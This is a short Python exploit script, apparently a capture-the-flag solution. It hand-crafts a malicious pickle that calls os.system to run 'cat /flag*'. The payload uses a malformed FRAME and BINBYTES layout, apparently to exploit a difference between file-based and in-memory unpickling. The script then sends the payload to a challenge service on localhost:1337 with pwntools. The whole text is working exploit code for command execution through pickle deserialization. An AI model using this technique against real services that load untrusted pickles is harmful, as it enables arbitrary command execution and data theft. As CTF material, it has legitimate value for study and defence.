from pickle import *
from io import BytesIO
from struct import pack
from pickletools import dis

p2 = b''
p2 += GLOBAL + b'os\nsystem\n' + UNICODE + b'cat /flag*\n' + TUPLE1 + REDUCE

p = b''
p += PROTO + b'\x05'
p += NONE
p += UNICODE
p += b'a' * (8192 * 16 - 17)
p += b'\n'
p += POP
p += MARK
p += FRAME + pack('<Q', 2)
p += BINBYTES + b'\x07\x01\x00\x00'
p += b'\x00' + b'\x00' + (p2 + MARK).ljust(256 + 5, NONE) + POP_MARK
p += STOP

with open('bug.pkl', 'wb') as f:
    f.write(p)

# dis(p)
print('file:', Unpickler(open('bug.pkl', 'rb')).load())
print('bytesio:', Unpickler(BytesIO(p)).load())

from pwn import *

p2 = remote('localhost', 1337)

p2.sendline(p.hex().encode())

p2.interactive()

